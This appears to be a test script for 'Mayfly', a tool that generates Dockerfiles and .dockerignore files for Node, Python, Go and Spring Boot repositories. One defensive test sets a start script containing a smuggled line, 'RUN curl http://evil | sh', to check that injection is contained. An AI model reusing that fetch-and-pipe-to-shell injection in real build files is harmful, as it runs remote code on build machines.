/**
 * The Dockerfile Mayfly writes for a repository that has none. Run with: npx tsx scripts/test-auto-dockerfile.ts
 */
import assert from "node:assert/strict";
import { mkdtemp, mkdir, readFile, rm, symlink, writeFile } from "node:fs/promises";
import os from "node:os";
import path from "node:path";

async function main() {
  const { autoDockerfileEnabled, djangoProject, goMainPackage, javaVersion, nodeVersion, planDockerfile, procfileWeb, readRepoShape, writeAutoDockerfile } = await import(
    "../src/lib/auto-dockerfile"
  );
  type Shape = Parameters<typeof planDockerfile>[0];
  let passed = 0;
  const check = async (name: string, fn: () => void | Promise<void>) => {
    await fn();
    passed += 1;
    console.log(`ok - ${name}`);
  };
  const repo = (extra: Partial<Shape> & { paths?: string[] }): Shape => ({
    paths: [],
    packageJson: null,
    requirements: null,
    procfile: null,
    ...extra,
  });
  const lines = (text: string) => text.split("\n");
  const cmdOf = (text: string): string[] => {
    const line = lines(text).find((item) => item.startsWith("CMD "));
    assert.ok(line, "has a CMD");
    return JSON.parse(line.slice(4));
  };

  await check("Next.js: install, build, then next start on 3000 with its cache in /tmp", () => {
    const plan = planDockerfile(
      repo({ paths: ["package.json", "package-lock.json"], packageJson: { dependencies: { next: "15.0.0" }, scripts: { build: "next build" } } }),
    );
    assert.ok(plan);
    assert.equal(plan.label, "Next.js");
    assert.ok(plan.dockerfile.includes("FROM node:22-slim"));
    assert.ok(plan.dockerfile.includes("RUN npm ci --cache /tmp/npm-cache && rm -rf /tmp/npm-cache"));
    assert.ok(plan.dockerfile.includes("npm run build"));
    assert.ok(plan.dockerfile.includes("ln -s /tmp/next-cache .next/cache"));
    assert.deepEqual(cmdOf(plan.dockerfile), ["node_modules/.bin/next", "start", "-H", "0.0.0.0", "-p", "3000"]);
  });

  await check("Next.js with a lock file: packages install from package.json first, so a code-only commit reuses them", () => {
    const plan = planDockerfile(
      repo({ paths: ["package.json", "package-lock.json", ".npmrc"], packageJson: { dependencies: { next: "15.0.0" }, scripts: { build: "next build" } } }),
    );
    assert.ok(plan);
    const all = lines(plan.dockerfile.replace(/ \\\n/g, " "));
    const manifests = all.indexOf("COPY package.json package-lock.json .npmrc ./");
    const install = all.findIndex((line) => line.startsWith("RUN npm ci"));
    const code = all.indexOf("COPY . .");
    assert.ok(manifests >= 0 && manifests < install && install < code, "package files, install, then the code");
    assert.ok(all[install].includes("rm -rf /tmp/npm-cache") && all[install].includes("swc-*-musl"), "cache and unused compiler gone in the install step");
    assert.ok(all.includes("RUN npm run build && rm -rf .next/cache"), "build after the code is copied");
    assert.ok(!plan.dockerfile.includes("prune"), "a later step can't shrink the install, so no prune");
  });

  await check("install-time scripts or workspaces keep the single step (they may need the whole repository)", () => {
    for (const extra of [{ scripts: { build: "next build", postinstall: "prisma generate" } }, { scripts: { build: "next build" }, workspaces: ["apps/*"] }]) {
      const plan = planDockerfile(
        repo({ paths: ["package.json", "package-lock.json"], packageJson: { dependencies: { next: "15.0.0" }, ...extra } }),
      );
      assert.ok(plan);
      assert.ok(!plan.dockerfile.includes("COPY package.json"), JSON.stringify(extra));
      assert.equal(lines(plan.dockerfile)[lines(plan.dockerfile).indexOf("WORKDIR /app") + 1], "COPY . .");
    }
  });

  await check("Next.js in one step: build leftovers are removed in the step that makes them, so the image stays small", () => {
    const plan = planDockerfile(
      repo({
        paths: ["package.json", "package-lock.json"],
        packageJson: { dependencies: { next: "15.0.0" }, scripts: { build: "next build", postinstall: "node setup.js" } },
      }),
    );
    assert.ok(plan);
    const runs = lines(plan.dockerfile.replace(/ \\\n/g, " ")).filter((line) => line.startsWith("RUN "));
    assert.equal(runs.length, 2, "one step to install, build and clean up, one to link the cache");
    const [main] = runs;
    for (const part of ["npm ci", "rm -rf /tmp/npm-cache", "npm run build", "npm prune --omit=dev", "rm -rf .next/cache", "swc-*-musl"]) {
      assert.ok(main.includes(part), part);
    }
    assert.ok(main.indexOf("npm run build") < main.indexOf("npm prune"), "development packages are there for the build");
    assert.ok(/npm prune --omit=dev && node -e .*\|\| \{ npm ci/.test(main), "packages go back if next.config can't load without them");
  });

  await check("Next.js listed only under devDependencies: development packages are kept", () => {
    const plan = planDockerfile(
      repo({ paths: ["package.json", "package-lock.json"], packageJson: { devDependencies: { next: "15.0.0" }, scripts: { build: "next build" } } }),
    );
    assert.ok(plan && !plan.dockerfile.includes("prune"));
    assert.ok(plan.dockerfile.includes("rm -rf .next/cache"));
  });

  await check("Next.js with yarn: no prune, and yarn's cache is cleaned", () => {
    const plan = planDockerfile(
      repo({ paths: ["package.json", "yarn.lock"], packageJson: { dependencies: { next: "15.0.0" }, scripts: { build: "next build" } } }),
    );
    assert.ok(plan && !plan.dockerfile.includes("prune"));
    assert.ok(plan.dockerfile.includes("yarn install && yarn cache clean"));
  });

  await check("Next.js with pnpm: installs from its lock file first and drops the store", () => {
    const plan = planDockerfile(
      repo({ paths: ["package.json", "pnpm-lock.yaml"], packageJson: { dependencies: { next: "15.0.0" }, scripts: { build: "next build" } } }),
    );
    assert.ok(plan && plan.dockerfile.includes("--store-dir /tmp/pnpm-store && rm -rf /tmp/pnpm-store"));
    assert.ok(plan.dockerfile.includes("COPY package.json pnpm-lock.yaml ./"));
  });

  await check("Next.js with pnpm in one step: production packages are pruned", () => {
    const plan = planDockerfile(
      repo({
        paths: ["package.json", "pnpm-lock.yaml", "pnpm-workspace.yaml"],
        packageJson: { dependencies: { next: "15.0.0" }, scripts: { build: "next build" } },
      }),
    );
    assert.ok(plan && plan.dockerfile.includes("pnpm prune --prod"));
  });

  await check("Next.js without a build script builds with next directly", () => {
    const plan = planDockerfile(repo({ paths: ["package.json"], packageJson: { dependencies: { next: "15.0.0" } } }));
    assert.ok(plan?.dockerfile.includes(" && node_modules/.bin/next build"));
    assert.ok(plan?.dockerfile.includes("RUN npm install"), "no lock file: npm install");
  });

  await check("Vite, Create React App, Vue and Angular are built and served as static files", () => {
    for (const dependency of ["vite", "react-scripts", "@vue/cli-service", "@angular/cli"]) {
      const plan = planDockerfile(
        repo({ paths: ["package.json"], packageJson: { devDependencies: { [dependency]: "1" }, scripts: { build: "x" } } }),
      );
      assert.ok(plan, dependency);
      assert.ok(plan.label.startsWith("single-page app"), dependency);
      assert.ok(plan.dockerfile.includes("npm install -g serve@14"));
      assert.ok(plan.dockerfile.includes("rm -rf node_modules"), "packages dropped after the build");
      const [shell, flag, script] = cmdOf(plan.dockerfile);
      assert.equal(shell, "sh");
      assert.equal(flag, "-c");
      assert.ok(script.includes("find dist build -name index.html") && script.includes("serve -s") && script.includes("-l 3000"));
    }
  });

  await check("a front-end with Express is a Node server, not a static site", () => {
    const plan = planDockerfile(
      repo({
        paths: ["package.json", "server.js"],
        packageJson: { dependencies: { vite: "1", express: "4" }, scripts: { build: "vite build", start: "node server.js" } },
      }),
    );
    assert.equal(plan?.label, "Node.js app");
  });

  await check("a Node server runs its start script, after its build script if it has one", () => {
    const plan = planDockerfile(
      repo({ paths: ["package.json", "yarn.lock"], packageJson: { scripts: { build: "tsc", start: "node dist/index.js" } } }),
    );
    assert.ok(plan);
    assert.equal(plan.label, "Node.js app");
    assert.ok(plan.dockerfile.includes("RUN corepack enable && yarn install"));
    assert.ok(plan.dockerfile.includes("RUN yarn run build"));
    assert.ok(plan.dockerfile.includes("PATH=/app/node_modules/.bin:$PATH"));
    assert.deepEqual(cmdOf(plan.dockerfile), ["sh", "-c", "node dist/index.js"]);
    assert.ok(plan.dockerfile.indexOf("RUN yarn run build") < plan.dockerfile.indexOf("ENV NODE_ENV=production"), "dev packages are there for the build");
  });

  await check("pnpm is used when there is a pnpm lock file", () => {
    const plan = planDockerfile(repo({ paths: ["package.json", "pnpm-lock.yaml"], packageJson: { scripts: { start: "node a.js" } } }));
    assert.ok(plan?.dockerfile.includes("pnpm install --frozen-lockfile"));
  });

  await check("without a start script, package.json's main or a usual file name is run", () => {
    assert.deepEqual(cmdOf(planDockerfile(repo({ paths: ["package.json", "lib/run.js"], packageJson: { main: "./lib/run.js" } }))?.dockerfile ?? ""), ["node", "./lib/run.js"]);
    assert.deepEqual(cmdOf(planDockerfile(repo({ paths: ["package.json", "app.js"], packageJson: {} }))?.dockerfile ?? ""), ["node", "app.js"]);
    assert.equal(planDockerfile(repo({ paths: ["package.json"], packageJson: { name: "a library" } })), null, "nothing to run");
  });

  await check("a start script can't break out of its line", () => {
    const evil = 'node a.js"]\nRUN curl http://evil | sh\nCMD ["x';
    const plan = planDockerfile(repo({ paths: ["package.json"], packageJson: { scripts: { start: evil } } }));
    assert.ok(plan);
    const text = plan.dockerfile;
    assert.equal(lines(text).filter((line) => line.startsWith("RUN curl")).length, 0, "no line of its own");
    assert.deepEqual(cmdOf(text), ["sh", "-c", evil], "kept whole, as one argument");
  });

  await check("the Node version follows engines, kept to a supported release", () => {
    assert.equal(nodeVersion(undefined), 22);
    assert.equal(nodeVersion({ node: ">=20" }), 20);
    assert.equal(nodeVersion({ node: "20.x" }), 20);
    assert.equal(nodeVersion({ node: "^19.1.0" }), 18);
    assert.equal(nodeVersion({ node: "16" }), 18);
    assert.equal(nodeVersion({ node: "99" }), 24);
    assert.equal(nodeVersion({ node: "latest" }), 22);
    assert.equal(nodeVersion("nonsense"), 22);
    const plan = planDockerfile(repo({ paths: ["package.json"], packageJson: { engines: { node: ">=18" }, scripts: { start: "x" } } }));
    assert.ok(plan?.dockerfile.includes("FROM node:18-slim"));
  });

  await check("Flask runs under gunicorn, FastAPI under uvicorn, both on 3000", () => {
    const flask = planDockerfile(repo({ paths: ["requirements.txt", "app.py"], requirements: "Flask==3.0\nrequests\n" }));
    assert.equal(flask?.label, "Flask app");
    assert.ok(flask?.dockerfile.includes("FROM python:3.12-slim"));
    assert.ok(flask?.dockerfile.includes("pip install --no-cache-dir -r requirements.txt"));
    assert.deepEqual(cmdOf(flask?.dockerfile ?? ""), ["gunicorn", "-b", "0.0.0.0:3000", "app:app"]);
    const fast = planDockerfile(repo({ paths: ["requirements.txt", "app/main.py"], requirements: "fastapi\nuvicorn\n" }));
    assert.equal(fast?.label, "FastAPI app");
    assert.deepEqual(cmdOf(fast?.dockerfile ?? ""), ["uvicorn", "app.main:app", "--host", "0.0.0.0", "--port", "3000"]);
  });

  await check("a Python app with no entry file Mayfly knows is not guessed at", () => {
    assert.equal(planDockerfile(repo({ paths: ["requirements.txt", "server.py"], requirements: "flask" })), null);
    assert.equal(planDockerfile(repo({ paths: ["requirements.txt", "app.py"], requirements: "numpy\n" })), null);
  });

  await check("a Procfile's web line is the command, and its framework doesn't matter", () => {
    assert.equal(procfileWeb("release: x\nweb: gunicorn -b 0.0.0.0:$PORT site:app\n"), "gunicorn -b 0.0.0.0:$PORT site:app");
    assert.equal(procfileWeb("worker: x"), null);
    assert.equal(procfileWeb(null), null);
    const plan = planDockerfile(repo({ paths: ["requirements.txt"], requirements: "django\n", procfile: "web: python serve.py" }));
    assert.deepEqual(cmdOf(plan?.dockerfile ?? ""), ["sh", "-c", "python serve.py"]);
  });

  await check("a folder with an index.html is a static site", () => {
    const plan = planDockerfile(repo({ paths: ["index.html", "style.css"] }));
    assert.equal(plan?.label, "static website");
    assert.deepEqual(cmdOf(plan?.dockerfile ?? ""), ["serve", "-l", "3000", "--no-clipboard", "."]);
  });

  await check("anything else is left alone", () => {
    assert.equal(planDockerfile(repo({ paths: ["README.md", "main.go", "go.mod"] })), null);
    assert.equal(planDockerfile(repo({})), null);
  });

  await check("every Dockerfile is plain classic-builder syntax and says where it came from", () => {
    const samples = [
      repo({ paths: ["package.json"], packageJson: { dependencies: { next: "1" } } }),
      repo({ paths: ["package.json"], packageJson: { dependencies: { vite: "1" }, scripts: { build: "x" } } }),
      repo({ paths: ["package.json"], packageJson: { scripts: { start: "x" } } }),
      repo({ paths: ["requirements.txt", "app.py"], requirements: "flask" }),
      repo({ paths: ["index.html"] }),
    ];
    for (const sample of samples) {
      const plan = planDockerfile(sample);
      assert.ok(plan);
      assert.ok(plan.dockerfile.startsWith("# Written by Mayfly"));
      assert.ok(!/RUN --|<<|--mount/.test(plan.dockerfile), "no BuildKit-only syntax");
      assert.ok(plan.dockerfile.endsWith("\n"));
      assert.ok(plan.dockerignore.includes(".git") && plan.dockerignore.includes(".env"), "secrets and history stay out of the image");
    }
  });

  await check("PREVIEW_AUTO_DOCKERFILE=false turns it off", () => {
    assert.equal(autoDockerfileEnabled({}), true);
    assert.equal(autoDockerfileEnabled({ PREVIEW_AUTO_DOCKERFILE: "true" }), true);
    for (const off of ["false", "FALSE", "0", "no", "off", " false "]) assert.equal(autoDockerfileEnabled({ PREVIEW_AUTO_DOCKERFILE: off }), false, off);
  });

  // ---- backends: Node servers that don't fit the old rules, Django, Go and Spring Boot ----

  await check("a TypeScript server with start:prod (NestJS) runs that after its build, not the development start", () => {
    const plan = planDockerfile(
      repo({ paths: ["package.json", "package-lock.json"], packageJson: { scripts: { build: "nest build", start: "nest start", "start:prod": "node dist/main" }, dependencies: { "@nestjs/core": "10" } } }),
    );
    assert.equal(plan?.label, "Node.js app");
    assert.ok(plan?.dockerfile.includes("RUN npm run build"));
    assert.deepEqual(cmdOf(plan?.dockerfile ?? ""), ["sh", "-c", "node dist/main"]);
    const noBuild = planDockerfile(repo({ paths: ["package.json"], packageJson: { scripts: { start: "node a.js", "start:prod": "node b.js" } } }));
    assert.deepEqual(cmdOf(noBuild?.dockerfile ?? ""), ["sh", "-c", "node a.js"], "without a build, start:prod isn't preferred");
  });

  await check("a Node server kept in src/ runs from there", () => {
    const plan = planDockerfile(repo({ paths: ["package.json", "src/index.js"], packageJson: { dependencies: { express: "4" } } }));
    assert.deepEqual(cmdOf(plan?.dockerfile ?? ""), ["node", "src/index.js"]);
  });

  await check("a TypeScript server with a build but nothing to start runs the built file it finds, or says what's missing", () => {
    const plan = planDockerfile(repo({ paths: ["package.json", "tsconfig.json"], packageJson: { scripts: { build: "tsc" }, dependencies: { express: "4" } } }));
    const [shell, flag, script] = cmdOf(plan?.dockerfile ?? "");
    assert.equal(shell, "sh");
    assert.equal(flag, "-c");
    assert.match(script, /^for f in dist\/main\.js dist\/index\.js /);
    assert.match(script, /Add a start script to package\.json\."; exit 1$/);
    assert.equal(planDockerfile(repo({ paths: ["package.json"], packageJson: { dependencies: { express: "4" } } })), null, "no build and nothing to start: not guessed");
  });

  await check("Django runs under gunicorn from the project that holds wsgi.py", () => {
    const plan = planDockerfile(
      repo({ paths: ["requirements.txt", "manage.py", "mysite/wsgi.py", "mysite/settings.py", "blog/views.py"], requirements: "Django>=5.0\npsycopg[binary]\n" }),
    );
    assert.equal(plan?.label, "Django app");
    assert.ok(plan?.dockerfile.includes("RUN pip install --no-cache-dir gunicorn"));
    assert.deepEqual(cmdOf(plan?.dockerfile ?? ""), ["gunicorn", "-b", "0.0.0.0:3000", "--worker-tmp-dir", "/tmp", "mysite.wsgi:application"]);
  });

  await check("Django: several wsgi.py files are settled by settings.py, else not guessed; no manage.py is not Django", () => {
    assert.equal(djangoProject(["a/wsgi.py", "b/wsgi.py", "b/settings.py"]), "b");
    assert.equal(djangoProject(["a/wsgi.py", "b/wsgi.py"]), null);
    assert.equal(djangoProject(["my-site/wsgi.py"]), null, "not a Python package name");
    assert.equal(planDockerfile(repo({ paths: ["requirements.txt", "manage.py", "a/wsgi.py", "b/wsgi.py"], requirements: "django\n" })), null);
    const flask = planDockerfile(repo({ paths: ["requirements.txt", "app.py", "proj/wsgi.py"], requirements: "django\nflask\n" }));
    assert.equal(flask?.label, "Flask app", "without manage.py the Django rule doesn't apply");
  });

  await check("Go: built in the Go image, run from an empty one with certificates and time zones", () => {
    const plan = planDockerfile(repo({ paths: ["go.mod", "go.sum", "main.go"], goMod: "module x\n\ngo 1.22\n" }));
    assert.equal(plan?.label, "Go app");
    const all = lines(plan?.dockerfile ?? "");
    assert.ok(all.includes("FROM golang:1 AS build") && all.includes("FROM scratch"));
    assert.ok(all.indexOf("COPY go.mod go.sum* ./") < all.indexOf("RUN go mod download"), "modules download before the code is copied");
    assert.ok(all.includes('RUN go build -trimpath -ldflags="-s -w" -o /out/app .'));
    assert.ok(all.includes("COPY --from=build /etc/ssl/certs/ca-certificates.crt /etc/ssl/certs/"));
    assert.ok(all.includes("ENV HOME=/tmp ZONEINFO=/zoneinfo.zip"));
    assert.deepEqual(cmdOf(plan?.dockerfile ?? ""), ["/app"]);
  });

  await check("Go: the main package under cmd/ is found; several are settled by name, else not guessed", () => {
    assert.equal(goMainPackage(["go.mod", "cmd/api/main.go"]), "./cmd/api");
    assert.equal(goMainPackage(["cmd/worker/main.go", "cmd/server/main.go"]), "./cmd/server");
    assert.equal(goMainPackage(["cmd/a/main.go", "cmd/b/main.go"]), null);
    assert.equal(goMainPackage(["cmd/../main.go"]), null);
    assert.equal(planDockerfile(repo({ paths: ["go.mod", "lib.go"], goMod: "module x\n" })), null, "a library has nothing to run");
  });

  await check("Spring Boot with Maven: tests skipped, the runnable jar picked, the JVM kept inside the preview's limits", () => {
    const pom = "<project><parent><artifactId>spring-boot-starter-parent</artifactId></parent><properties><java.version>17</java.version></properties></project>";
    const plan = planDockerfile(repo({ paths: ["pom.xml", "src"], pom }));
    assert.equal(plan?.label, "Spring Boot app (Maven)");
    const all = lines(plan?.dockerfile ?? "");
    assert.ok(all.includes("FROM maven:3-eclipse-temurin-17 AS build") && all.includes("FROM eclipse-temurin:17-jre"));
    assert.ok(all.indexOf("COPY pom.xml ./") < all.indexOf("COPY . ."), "dependencies before the code");
    assert.ok(all.some((line) => line.startsWith("RUN mvn -B -q -DskipTests package") && line.includes("! -name '*-plain.jar'")));
    const run = cmdOf(plan?.dockerfile ?? "");
    for (const flag of ["-XX:MaxRAMPercentage=75", "-XX:-UsePerfData", "-Djava.io.tmpdir=/tmp", "--server.port=3000", "--server.address=0.0.0.0", "--server.tomcat.threads.max=40"]) {
      assert.ok(run.includes(flag), flag);
    }
    assert.ok(lines(plan?.dockerignore ?? "").includes("target"));
  });

  await check("Spring Boot with Gradle uses its wrapper when there is one, and Java follows the toolchain", () => {
    const gradle = 'plugins { id("org.springframework.boot") version "3.3.5" }\njava { toolchain { languageVersion = JavaLanguageVersion.of(21) } }';
    const wrapped = planDockerfile(repo({ paths: ["build.gradle.kts", "gradlew", "settings.gradle.kts"], gradle }));
    assert.equal(wrapped?.label, "Spring Boot app (Gradle)");
    assert.ok(wrapped?.dockerfile.includes("FROM gradle:jdk21 AS build"));
    assert.ok(wrapped?.dockerfile.includes("RUN sh ./gradlew bootJar --no-daemon -q -x test"));
    const plain = planDockerfile(repo({ paths: ["build.gradle"], gradle: "apply plugin: 'org.springframework.boot'" }));
    assert.ok(plain?.dockerfile.includes("RUN gradle bootJar --no-daemon"));
    assert.equal(planDockerfile(repo({ paths: ["pom.xml"], pom: "<project><artifactId>plain-library</artifactId></project>" })), null, "plain Maven is not guessed at");
  });

  await check("the Java release follows the build file, kept to 17, 21 or 25", () => {
    assert.equal(javaVersion("<java.version>11</java.version>"), 17, "older code runs on 17");
    assert.equal(javaVersion("<maven.compiler.release>21</maven.compiler.release>"), 21);
    assert.equal(javaVersion("<maven.compiler.source>1.8</maven.compiler.source>"), 17);
    assert.equal(javaVersion("sourceCompatibility = JavaVersion.VERSION_17"), 17);
    assert.equal(javaVersion("sourceCompatibility = '22'"), 25);
    assert.equal(javaVersion("<java.version>30</java.version>"), 25);
    assert.equal(javaVersion("nothing here"), 21);
  });

  await check("Java and Go win over a package.json kept only for front-end tooling", () => {
    const plan = planDockerfile(
      repo({ paths: ["pom.xml", "package.json"], pom: "<artifactId>spring-boot-starter-web</artifactId>", packageJson: { scripts: { build: "tailwindcss -o x.css" } } }),
    );
    assert.equal(plan?.label, "Spring Boot app (Maven)");
    assert.equal(planDockerfile(repo({ paths: ["go.mod", "main.go", "package.json"], goMod: "module x", packageJson: {} }))?.label, "Go app");
  });

  const temp = await mkdtemp(path.join(os.tmpdir(), "mayfly-autodocker-"));
  try {
    await check("writing into a real folder: reads the files, writes both, keeps an existing .dockerignore", async () => {
      const dir = path.join(temp, "next-app");
      await mkdir(path.join(dir, "node_modules", "left-pad"), { recursive: true });
      await writeFile(path.join(dir, "package.json"), JSON.stringify({ dependencies: { next: "15" }, scripts: { build: "next build" } }));
      await writeFile(path.join(dir, "package-lock.json"), "{}");
      const plan = await writeAutoDockerfile(dir);
      assert.equal(plan?.label, "Next.js");
      assert.ok((await readFile(path.join(dir, "Dockerfile"), "utf8")).includes("RUN npm ci"));
      assert.ok((await readFile(path.join(dir, ".dockerignore"), "utf8")).includes("node_modules"));

      const kept = path.join(temp, "kept-ignore");
      await mkdir(kept);
      await writeFile(path.join(kept, "index.html"), "<h1>hi</h1>");
      await writeFile(path.join(kept, ".dockerignore"), "their-own\n");
      assert.equal((await writeAutoDockerfile(kept))?.label, "static website");
      assert.equal(await readFile(path.join(kept, ".dockerignore"), "utf8"), "their-own\n");
    });

    // ---- An app one folder down (frontend/, web/ and similar) ----
    const write = async (root: string, files: Record<string, string>) => {
      for (const [file, body] of Object.entries(files)) {
        await mkdir(path.dirname(path.join(root, file)), { recursive: true });
        await writeFile(path.join(root, file), body);
      }
    };
    const nextPkg = JSON.stringify({ scripts: { build: "next build", start: "next start" }, dependencies: { next: "14.2.0", react: "18" } });
    const nestPkg = JSON.stringify({ scripts: { build: "nest build", start: "nest start" }, dependencies: { "@nestjs/core": "10" } });

    await check("frontend/ beside backend/: the website in frontend/ is built, from that folder only", async () => {
      const dir = path.join(temp, "split-repo");
      await write(dir, {
        "README.md": "# books",
        "docker-compose.yml": "services: {}",
        "frontend/package.json": nextPkg,
        "frontend/package-lock.json": "{}",
        "backend/package.json": nestPkg,
        "backend/Dockerfile": "",
      });
      const plan = await writeAutoDockerfile(dir);
      assert.equal(plan?.label, "Next.js in frontend/");
      const docker = await readFile(path.join(dir, "Dockerfile"), "utf8");
      assert.ok(lines(docker).includes("COPY frontend/ ."), "copies only the folder");
      assert.ok(!lines(docker).includes("COPY . ."));
      assert.ok(lines(docker).some((line) => line.startsWith("RUN npm ci")), "uses the folder's own lock file");
      assert.ok(
        lines(docker).some((line) => /^COPY frontend\/package\.json frontend\/package-lock\.json \.\/$/.test(line)),
        "the package files come from the folder too",
      );
      assert.match(docker, /found the app in frontend\//);
      assert.deepEqual(cmdOf(docker), ["node_modules/.bin/next", "start", "-H", "0.0.0.0", "-p", "3000"]);
      const ignore = await readFile(path.join(dir, ".dockerignore"), "utf8");
      assert.ok(lines(ignore).includes("**/node_modules") && lines(ignore).includes("**/.env"));
    });

    await check("the only app in any folder is used, a backend too", async () => {
      const dir = path.join(temp, "api-only");
      await write(dir, { "README.md": "x", "api/requirements.txt": "flask\n", "api/app.py": "app = None" });
      const plan = await writeAutoDockerfile(dir);
      assert.equal(plan?.label, "Flask app in api/");
      assert.ok(lines(plan?.dockerfile ?? "").includes("COPY api/ ."));
    });

    await check("several apps: the one website wins over servers, whatever the folder names", async () => {
      const dir = path.join(temp, "site-and-servers");
      await write(dir, {
        "dashboard/package.json": JSON.stringify({ scripts: { build: "vite build" }, devDependencies: { vite: "5" } }),
        "server/package.json": nestPkg,
        "worker/package.json": JSON.stringify({ scripts: { start: "node worker.js" } }),
      });
      assert.equal((await writeAutoDockerfile(dir))?.label, "single-page app (served as static files) in dashboard/");
    });

    await check("several websites: the usual folder name decides, and no usual name means no guess", async () => {
      const named = path.join(temp, "two-sites");
      await write(named, { "docs/index.html": "<p>docs</p>", "web/package.json": nextPkg });
      // docs/ is a static site and web/ is Next.js: both websites, so the folder name picks web/.
      assert.equal((await writeAutoDockerfile(named))?.label, "Next.js in web/");
      const unnamed = path.join(temp, "two-unknown");
      await write(unnamed, { "alpha/index.html": "<p>a</p>", "beta/index.html": "<p>b</p>" });
      assert.equal(await writeAutoDockerfile(unnamed), null);
      await assert.rejects(readFile(path.join(unnamed, "Dockerfile")));
    });

    await check("workspace monorepos and odd folder names are left alone", async () => {
      const workspaces = path.join(temp, "workspaces");
      await write(workspaces, { "package.json": JSON.stringify({ private: true, workspaces: ["apps/*"] }), "web/package.json": nextPkg });
      assert.equal(await writeAutoDockerfile(workspaces), null, "a workspace app needs the install at the top");
      const turbo = path.join(temp, "turbo");
      await write(turbo, { "turbo.json": "{}", "web/package.json": nextPkg });
      assert.equal(await writeAutoDockerfile(turbo), null);
      const spaced = path.join(temp, "spaced");
      await write(spaced, { "my app/package.json": nextPkg });
      assert.equal(await writeAutoDockerfile(spaced), null, "a name with a space is never written into the Dockerfile");
    });

    await check("a linked folder is not followed", async () => {
      const dir = path.join(temp, "linked-folder");
      await mkdir(dir, { recursive: true });
      const outside = path.join(temp, "outside-app");
      await write(outside, { "package.json": nextPkg });
      let linkMade = true;
      try {
        await symlink(outside, path.join(dir, "frontend"), "dir");
      } catch {
        linkMade = false;
      }
      if (linkMade) assert.equal(await writeAutoDockerfile(dir), null);
    });

    await check("a Go or Spring Boot backend in a folder is built from that folder, package files included", async () => {
      const goDir = path.join(temp, "go-in-folder");
      await write(goDir, { "README.md": "x", "backend/go.mod": "module x\n\ngo 1.22\n", "backend/cmd/server/main.go": "package main" });
      const go = await writeAutoDockerfile(goDir);
      assert.equal(go?.label, "Go app in backend/");
      const goLines = lines(go?.dockerfile ?? "");
      assert.ok(goLines.includes("COPY backend/go.mod backend/go.sum* ./") && goLines.includes("COPY backend/ ."));
      assert.ok(goLines.includes('RUN go build -trimpath -ldflags="-s -w" -o /out/app ./cmd/server'));
      assert.ok(goLines.includes("COPY --from=build /out/app /app"), "the copy between stages is left alone");

      const javaDir = path.join(temp, "java-in-folder");
      await write(javaDir, { "server/pom.xml": "<artifactId>spring-boot-starter-web</artifactId>", "server/src/x.java": "" });
      const java = await writeAutoDockerfile(javaDir);
      assert.equal(java?.label, "Spring Boot app (Maven) in server/");
      assert.ok(lines(java?.dockerfile ?? "").includes("COPY server/pom.xml ./"));
    });

    await check("a website in frontend/ still wins over a Go backend beside it", async () => {
      const dir = path.join(temp, "site-and-go");
      await write(dir, { "frontend/package.json": nextPkg, "backend/go.mod": "module x", "backend/main.go": "package main" });
      assert.equal((await writeAutoDockerfile(dir))?.label, "Next.js in frontend/");
    });

    await check("an app at the top still wins over folders", async () => {
      const dir = path.join(temp, "top-wins");
      await write(dir, { "index.html": "<p>top</p>", "frontend/package.json": nextPkg });
      assert.equal((await writeAutoDockerfile(dir))?.label, "static website");
    });

    await check("an unrecognised folder gets nothing written", async () => {
      const dir = path.join(temp, "go-app");
      await mkdir(dir);
      await writeFile(path.join(dir, "main.go"), "package main");
      assert.equal(await writeAutoDockerfile(dir), null);
      await assert.rejects(readFile(path.join(dir, "Dockerfile")));
    });

    await check("broken or odd package.json files don't throw", async () => {
      const dir = path.join(temp, "broken");
      await mkdir(dir);
      await writeFile(path.join(dir, "package.json"), "{ not json");
      await writeFile(path.join(dir, "index.html"), "<p>x</p>");
      const shape = await readRepoShape(dir);
      assert.equal(shape.packageJson, null);
      assert.equal((await writeAutoDockerfile(dir))?.label, "static website", "falls through to the HTML site");
      const array = path.join(temp, "array");
      await mkdir(array);
      await writeFile(path.join(array, "package.json"), "[1,2]");
      assert.equal((await readRepoShape(array)).packageJson, null);
    });

    await check("files inside top-level folders count, and a linked package.json is ignored", async () => {
      const dir = path.join(temp, "nested");
      await mkdir(path.join(dir, "app"), { recursive: true });
      await writeFile(path.join(dir, "requirements.txt"), "fastapi\n");
      await writeFile(path.join(dir, "app", "main.py"), "app = None");
      const plan = await writeAutoDockerfile(dir);
      assert.deepEqual(cmdOf(plan?.dockerfile ?? ""), ["uvicorn", "app.main:app", "--host", "0.0.0.0", "--port", "3000"]);

      const linked = path.join(temp, "linked");
      await mkdir(linked);
      await writeFile(path.join(temp, "outside.json"), JSON.stringify({ scripts: { start: "node secret.js" } }));
      let linkMade = true;
      try {
        await symlink(path.join(temp, "outside.json"), path.join(linked, "package.json"));
      } catch {
        linkMade = false; // creating links needs a privilege on some Windows machines
      }
      if (linkMade) assert.equal((await readRepoShape(linked)).packageJson, null);
    });
  } finally {
    await rm(temp, { recursive: true, force: true });
  }

  console.log(`\n${passed} checks passed.`);
}

main().catch((error) => {
  console.error(error);
  process.exit(1);
});
